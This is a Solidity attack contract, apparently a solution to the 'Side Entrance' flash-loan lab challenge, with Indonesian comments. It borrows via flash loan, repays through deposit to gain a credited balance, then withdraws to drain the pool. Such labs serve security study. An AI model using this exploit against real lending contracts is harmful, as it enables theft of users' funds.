// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

interface ISideEntranceLenderPool {
    function flashLoan(uint256 amount) external;
    function deposit() external payable;
    function withdraw() external;
}

contract SideEntranceAttacker {
    ISideEntranceLenderPool pool;

    constructor(address _pool) {
        pool = ISideEntranceLenderPool(_pool);
    }

    function attack(uint256 amount) external {
        pool.flashLoan(amount);
        pool.withdraw(); // Tarik duit yang udah "disetor" tadi
    }

    // Callback yang dipanggil pas flashLoan
    function execute() external payable {
        require(msg.sender == address(pool), "Only pool");
        pool.deposit{value: msg.value}(); // Balikin duit pakai deposit biar dapet kuitansi
    }

    receive() external payable {}
}